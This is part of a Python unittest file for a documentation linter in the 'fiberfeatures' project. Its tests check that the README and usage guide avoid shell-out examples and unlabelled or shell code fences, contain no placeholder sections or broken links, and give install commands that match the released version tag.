        for text in (register().replace("adopted = true\n", ""), "[brick]\npackage = \"fiberfeatures\"\n"):
            with self.subTest(text=text):
                self.write("tools/gates_register.toml", text)
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    self.assertEqual(docs.main([str(self.root)]), 0)
                    self.assertEqual(docs.main([str(self.root), "--audit"]), 1)
                self.assertIn("inactive", out.getvalue())
        with contextlib.redirect_stdout(io.StringIO()):
            self.write("tools/gates_register.toml", register())
            self.assertEqual(docs.main([str(self.root)]), 1)
            self.write("tools/gates_register.toml", register().replace("adopted = true", "adopted = false"))
            self.assertEqual(docs.main([str(self.root)]), 1)

    # Re-review of 33a115e (8 December 2026): one regression test per finding.
    def test_s2_shell_outs_through_imports_and_aliases_fail(self):
        call = "import fiberfeatures\nfiberfeatures.run_folder('RUN')\n"
        for code in ("from os import system\nsystem('fiberfeatures run RUN')",
                     "import os as o\no.system('fiberfeatures run')", "from os import popen as p\np('x')",
                     "import os\nos.execvp('fiberfeatures', ['x'])", "import os\nos.spawnl(0, 'x')",
                     "import os\nrun = os.system\nrun('x')", "__import__('os').system('x')",
                     "__import__('subprocess').run(['fiberfeatures'])",
                     "import importlib\nimportlib.import_module('subprocess').run(['x'])",
                     "from os import *\nsystem('x')"):
            with self.subTest(code=code):
                example = f"<!-- usage: first-analysis -->\n```python\n{call}{code}\n```"
                self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, example))
                self.assertIn("D2 docs/usage.md::Your first analysis python-example", self.keys())
        example = f"<!-- usage: first-analysis -->\n```python\nimport os\nfrom os import path\n{call}print(os.path.join('a', 'b'), path.sep)\n```"
        self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, example))
        self.assertEqual(self.keys(), set())

    def test_s3_fences_inside_details_are_checked(self):
        settings = "## Change the settings\n\nA real explanation."
        for fence, rule in (("```\nfiberfeatures run RUN\n```", "unlabelled-fence"),
                            ("```bash\ngit clone https://github.com/CellMigrationLab/fiberfeatures.git\n```", "shell-example")):
            with self.subTest(rule=rule):
                details = f"{settings}\n\n<details>\n<summary>CLI</summary>\n\n{fence}\n\n</details>"
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, details))
                self.assertIn(f"D2 docs/usage.md::Change the settings {rule}", self.keys())
        details = f"{settings}\n\n<details>\n<summary>Output</summary>\n\n```text\nOK\n```\n\n</details>"
        self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, details))
        self.assertEqual(self.keys(), set())

    def test_s3_every_shell_language_is_restricted(self):
        settings = "## Change the settings\n\nA real explanation."
        for language in ("bash", "fish", "pwsh", "powershell", "zsh", "sh", "shell", "bat", "cmd", "console"):
            with self.subTest(language=language):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n```{language}\ncd X\n```"))
                self.assertIn("D2 docs/usage.md::Change the settings shell-example", self.keys())
                self.write(docs.GUIDE, page(docs.GUIDE).replace("```bash\n" + INSTALL, f"```{language}\n" + INSTALL))
                self.assertEqual(self.keys(), set())

    def test_s4_code_and_placeholder_lines_are_not_prose(self):
        for body in ("`one two three`", "`one` `two` `three` words", "    one two three", "\tone two three",
                     "todo: write this section", "**TODO** write this section.", "[TODO] write this section.",
                     "_tbd_: write this section", "Fixme: write this section", "Write this section later (TODO).",
                     "`TODO` write this section"):
            with self.subTest(body=body):
                self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", f"## Limitations\n\n{body}"))
                self.assertIn("D1 README.md::Limitations empty-section", self.keys())
        for body in ("Run `fiberfeatures` on one folder.", "1. Step one\n\n    Then check the result table.",
                     "A first line\n    continued here as prose."):
            with self.subTest(body=body):
                self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", f"## Limitations\n\n{body}"))
                self.assertEqual(self.keys(), set())

    def test_s6_notebook_links_are_normalised(self):
        notebook = '{"cells": [{"cell_type": "code", "source": ["pass"]}]}'
        self.write("notebooks/A.ipynb", notebook)
        self.write("notebooks/Bench.ipynb", notebook)
        self.write("examples/demo.ipynb", notebook)
        absent = "No user-facing notebook is available."
        self.write("tools/gates_register.toml", register(other=["notebooks/A.ipynb", "notebooks/Bench.ipynb"]))
        self.write(docs.GUIDE, page(docs.GUIDE).replace(absent, f"{absent}\n\nSee [the demo](../examples/demo.ipynb)."))
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-link", self.keys())
        self.write("tools/gates_register.toml", register(user=["notebooks/A.ipynb"], other=["notebooks/Bench.ipynb"]))
        for other in ("../notebooks/Bench.ipynb#top", "./../notebooks/Bench.ipynb", "../examples/demo.ipynb"):
            with self.subTest(other=other):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(absent, f"[Open](../notebooks/A.ipynb) and [more]({other})"))
                self.assertIn("D2 docs/usage.md::Your first analysis notebook-link", self.keys())
        for user in ("./../notebooks/A.ipynb", "../notebooks/A.ipynb#first-cell", "../notebooks/./A.ipynb"):
            with self.subTest(user=user):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(absent, f"[Open the notebook]({user})"))
                self.assertEqual(self.keys(), set())

    def test_s9_protected_anchor_needs_a_markdown_fragment(self):
        self.write("docs/README.md", "# Docs\n\n## Analysis guides\n\nList.\n")
        self.write("docs/ref.html", "<h2 id='a'>A</h2>\n")
        for bad in ("docs/README.md#", "docs/ref.html#zzz", "docs/ref.html#a"):
            with self.subTest(bad=bad):
                self.write("tools/gates_register.toml", register(extra=f'protected_anchors = ["{bad}"]\n'))
                self.assertIn("D2 tools/gates_register.toml::[documentation] protected-anchor", self.keys())

    def test_s5_nested_fences_root_relative_and_angle_links(self):
        nested = ('1. Run it:\n\n    <!-- usage: first-analysis -->\n    ```python\n    import fiberfeatures\n'
                  '    fiberfeatures.run_folder("RUN")\n    handlers = [print]\n    handlers[0](RUN)\n    ```')
        self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, nested))
        self.assertEqual(self.keys(), set())
        self.write("docs/my guide.md", "# Guide\n")
        documentation = "## Documentation\n\nA real explanation."
        for link in ("/docs/usage.md", "/docs/usage.md#installation", "<docs/my guide.md>"):
            with self.subTest(link=link):
                self.write(docs.README, page(docs.README).replace(documentation, f"{documentation} [x]({link})"))
                self.assertEqual(self.keys(), set())
        for link in ("/docs/missing.md", "<docs/no guide.md>"):
            with self.subTest(link=link):
                self.write(docs.README, page(docs.README).replace(documentation, f"{documentation} [x]({link})"))
                self.assertIn("D1 README.md::Documentation broken-link", self.keys())

    def test_s1_own_install_anywhere_holds_the_tag(self):
        invented = INSTALL.replace("@v0.9.0", "@v9.9.9")
        before = "## Prepare your inputs\n\nA real explanation."
        limitations = "## Limitations\n\nA real explanation."
        cases = ((docs.GUIDE, before, f"{before}\n\n```bash\n{invented}\n```", "D2 docs/usage.md::Installation install-tag"),
                 (docs.GUIDE, before, f"{before} Or run `pip install fiberfeatures==9.9.9` instead.", "D2 docs/usage.md::Installation install-tag"),
                 (docs.README, limitations, f"{limitations}\n\n```bash\n{invented}\n```", "D1 README.md::<page> install-tag"),
                 (docs.README, limitations, f"{limitations} Install with `pip install fiberfeatures==9.9.9` today.", "D1 README.md::<page> install-tag"),
                 (docs.README, limitations, f'{limitations} Install with `pip install "git+https://github.com/CellMigrationLab/fiberfeatures@v9.9.9"`.', "D1 README.md::<page> install-tag"))
        for file, old, new, key in cases:
            with self.subTest(new=new):
                self.write(file, page(file).replace(old, new))
                self.assertIn(key, self.keys())
                self.write(file, page(file))
        self.write(docs.README, page(docs.README).replace(limitations, f"{limitations}\n\n```bash\n{INSTALL}\n```"))
        self.assertEqual(self.keys(), set())
        # The upcoming release that the guide marks may be named in the README too.
        git(self.root, "tag", "-d", "v0.9.0")
        self.write(docs.GUIDE, page(docs.GUIDE).replace("Install the released", "Upcoming release: v0.9.0 is not tagged yet.\n\nInstall the released"))
        self.assertEqual(self.keys(), set())
        self.write(docs.GUIDE, page(docs.GUIDE))
        self.assertIn("D1 README.md::<page> install-tag", self.keys())

    # Re-check of ac879a2 (8 December 2026).
    def test_s3_console_prompts_and_output(self):
        for language in ("console", "shell-session", "shellsession"):
            for session in (f"$ {INSTALL}", f"$ {INSTALL}\nSuccessfully installed fiberfeatures-0.9.0",
                            f"PS> {INSTALL}", f"% {INSTALL}\nCollecting fiberfeatures", f"> {INSTALL}"):
                with self.subTest(language=language, session=session):
                    self.write(docs.GUIDE, page(docs.GUIDE).replace(f"```bash\n{INSTALL}", f"```{language}\n{session}"))
                    self.assertEqual(self.keys(), set())
            with self.subTest(language=language, cli=True):
                cli = f"$ {INSTALL}\nSuccessfully installed fiberfeatures-0.9.0\n$ pip install -e ."
                self.write(docs.GUIDE, page(docs.GUIDE).replace(f"```bash\n{INSTALL}", f"```{language}\n{cli}"))
                self.assertIn("D2 docs/usage.md::Installation shell-example", self.keys())
        self.write(docs.GUIDE, page(docs.GUIDE).replace(f"```bash\n{INSTALL}", f"```bash\n$ {INSTALL}"))
        self.assertIn("D2 docs/usage.md::Installation shell-example", self.keys())

    def test_s4_placeholder_word_inside_prose_counts(self):
        for body in ("The reader ignores rows whose status column says TODO or TBD.",
                     "Rows marked todo are skipped by the reader."):
            with self.subTest(body=body):
                self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", f"## Limitations\n\n{body}"))
                self.assertEqual(self.keys(), set())
        for body in ("TODO write this section.", "FIXME: write this section", "Write this section later [TODO].",
                     "Write this section **TBD** soon."):
            with self.subTest(body=body):
                self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", f"## Limitations\n\n{body}"))
                self.assertIn("D1 README.md::Limitations empty-section", self.keys())

    def test_s1_other_install_forms_hold_the_tag(self):
        limitations = "## Limitations\n\nA real explanation."
        for line in ('pip install "fiberfeatures @ git+https://github.com/cellmigrationlab/fiberfeatures.git@v9.9.9"',
                     'pip install "git+ssh://git@github.com/CellMigrationLab/fiberfeatures.git@v9.9.9"',
                     "pip install https://github.com/CellMigrationLab/fiberfeatures/archive/refs/tags/v9.9.9.zip",
                     "pip install fiberfeatures~=9.9.9", "pip install 'fiberfeatures>=9.9.9'",
                     "uv add fiberfeatures==9.9.9", "uv pip install fiberfeatures==9.9.9", "pipx install fiberfeatures==9.9.9"):
            with self.subTest(line=line):
                self.write(docs.README, page(docs.README).replace(limitations, f"{limitations} Or use `{line}` today."))
                self.assertIn("D1 README.md::<page> install-tag", self.keys())
        for line in ("pip install fiberfeatures>=0.9.0", "uv add fiberfeatures==0.9.0",
                     "pip install https://github.com/CellMigrationLab/fiberfeatures/archive/refs/tags/v0.9.0.zip"):
            with self.subTest(line=line):
                self.write(docs.README, page(docs.README).replace(limitations, f"{limitations} Or use `{line}` today."))
                self.assertEqual(self.keys(), set())

    def test_s3_fences_inside_blockquotes_are_checked(self):
        settings = "## Change the settings\n\nA real explanation."
        for fence, rule in (("> ```\n> fiberfeatures run RUN\n> ```", "unlabelled-fence"),
                            ("> ```bash\n> cd RUN\n> ```", "shell-example"),
                            (">```bash\n>cd RUN", "shell-example")):
            with self.subTest(fence=fence):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n{fence}"))
                self.assertIn(f"D2 docs/usage.md::Change the settings {rule}", self.keys())
        self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n> ```text\n> OK\n> ```\n\nMore text after the quote."))
        self.assertEqual(self.keys(), set())

    # Spec issue 111: low residuals after #107.
    def test_s3_unprompted_command_in_a_prompted_session_is_not_output(self):
        self.write("pyproject.toml", '[project]\nname = "fiberfeatures"\nversion = "0.9.0"\n\n'
                                     '[project.scripts]\nfibers = "fiberfeatures.cli:main"\n')
        for language in ("console", "shell-session"):
            for line in ("python -m fiberfeatures RUN", "pip install -e .", "./fibers run RUN", "git clone RUN"):
                with self.subTest(language=language, line=line):
                    self.write(docs.GUIDE, page(docs.GUIDE).replace(
                        f"```bash\n{INSTALL}", f"```{language}\n$ {INSTALL}\nSuccessfully installed fiberfeatures-0.9.0\n{line}"))
                    self.assertIn("D2 docs/usage.md::Installation shell-example", self.keys())
        # Output, however long, still passes.
        output = "Collecting fiberfeatures\n  Cloning https://github.com/CellMigrationLab/fiberfeatures.git\n" \
                 "  Running command git clone -q\nSuccessfully installed fiberfeatures-0.9.0"
        self.write(docs.GUIDE, page(docs.GUIDE).replace(f"```bash\n{INSTALL}", f"```console\n$ {INSTALL}\n{output}"))
        self.assertEqual(self.keys(), set())

    def test_s3_unprompted_brick_command_in_the_readme_is_refused(self):
        # The S3 amendment is for the entry guide only: in README.md an unprompted brick command in a
        # prompted session is still a command, not output, and is refused (Spec issue 111).
        self.write("pyproject.toml", '[project]\nname = "fiberfeatures"\nversion = "0.9.0"\n\n'
                                     '[project.scripts]\nfibers = "fiberfeatures.cli:main"\n')
        documentation = "## Documentation\n\nA real explanation."
        for language in ("console", "shell-session"):
            for line in ("fiberfeatures run RUN", "fibers run RUN", "morphoobjects run RUN"):
                with self.subTest(language=language, line=line):
                    session = f"```{language}\n$ {INSTALL}\nSuccessfully installed fiberfeatures-0.9.0\n{line}\n```"
                    self.write(docs.README, page(docs.README).replace(documentation, f"{documentation}\n\n{session}"))
                    self.assertIn("D1 README.md::Documentation shell-example", self.keys())
                    self.write(docs.README, page(docs.README))
                    session = f"```{language}\n$ {INSTALL}\nSuccessfully installed fiberfeatures-0.9.0\n$ {line}\n```"
                    settings = "## Change the settings\n\nA real explanation."
                    self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n{session}"))
                    self.assertEqual(self.keys(), set())  # the same command passes in the entry guide
                    self.write(docs.GUIDE, page(docs.GUIDE))

    def test_s3_fences_in_nested_blockquotes_are_checked(self):
        settings = "## Change the settings\n\nA real explanation."
        for fence, rule in ((">> ```bash\n>> cd RUN\n>> ```", "shell-example"),
                            ("> > ```bash\n> > cd RUN\n> > ```", "shell-example"),
                            (">>> ```\n>>> fiberfeatures run RUN\n>>> ```", "unlabelled-fence"),
                            ("> Note:\n>\n>> ```sh\n>> cd RUN", "shell-example")):
            with self.subTest(fence=fence):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n{fence}"))
                self.assertIn(f"D2 docs/usage.md::Change the settings {rule}", self.keys())
        for fence in (">> ```text\n>> OK\n>> ```", ">> ```console\n>> $ " + INSTALL + "\n>> ```",
                      ">> ```text\n>> OK\n> ```bash\n> cd RUN"):
            with self.subTest(fence=fence):
                # the last: the inner quote ends at a one-level line, which is quoted prose, not its fence
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, f"{settings}\n\n{fence}\n\nMore text."))
                keys = self.keys()
                if fence.endswith("RUN"):
                    self.assertIn("D2 docs/usage.md::Change the settings shell-example", keys)
                else:
                    self.assertEqual(keys, set())

    def test_s1_codeload_www_poetry_and_pixi_installs_hold_the_tag(self):
        limitations = "## Limitations\n\nA real explanation."
        for line in ("pip install https://codeload.github.com/CellMigrationLab/fiberfeatures/zip/refs/tags/v9.9.9",
                     "pip install https://codeload.github.com/CellMigrationLab/fiberfeatures/tar.gz/v9.9.9",
                     'pip install "git+https://www.github.com/CellMigrationLab/fiberfeatures@v9.9.9"',
                     'pip install "fiberfeatures @ git+https://www.github.com/CellMigrationLab/fiberfeatures.git@v9.9.9"',
                     "poetry add fiberfeatures==9.9.9", "poetry add fiberfeatures@^9.9.9",
                     "pixi add --pypi fiberfeatures==9.9.9", "pdm add fiberfeatures==9.9.9"):
            with self.subTest(line=line):
                self.write(docs.README, page(docs.README).replace(limitations, f"{limitations} Or use `{line}` today."))
                self.assertIn("D1 README.md::<page> install-tag", self.keys())
        for line in ("pip install https://codeload.github.com/CellMigrationLab/fiberfeatures/zip/refs/tags/v0.9.0",
                     'pip install "git+https://www.github.com/CellMigrationLab/fiberfeatures@v0.9.0"',
                     "poetry add fiberfeatures@^0.9.0", "pixi add --pypi fiberfeatures==0.9.0",
                     "poetry add morphoobjects==9.9.9"):
            with self.subTest(line=line):
                self.write(docs.README, page(docs.README).replace(limitations, f"{limitations} Or use `{line}` today."))
                self.assertEqual(self.keys(), set())

    # Independent review of PR 114.
    def test_s3_output_lines_that_are_not_exact_commands_pass(self):
        for output in ("Python 3.11.9 detected", "Set up complete.", "Source distribution built",
                       "fiberfeatures 0.9.0 installed", "Make sure to restart the kernel."):
            with self.subTest(output=output):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(f"```bash\n{INSTALL}", f"```console\n$ {INSTALL}\n{output}"))
                self.assertEqual(self.keys(), set())

    def test_s1_an_at_sign_in_prose_is_not_a_pin(self):
        limitations = "## Limitations\n\nA real explanation."
        for text in ("To install, write to fiberfeatures@2lab.org.", "We install via the fiberfeatures@1.0 API of napari.",
                     "Use `poetry add fiberfeatures@0.9.0` today."):
            with self.subTest(text=text):
                self.write(docs.README, page(docs.README).replace(limitations, f"{limitations} {text}"))
                self.assertEqual(self.keys(), set())

if __name__ == "__main__":
    unittest.main()
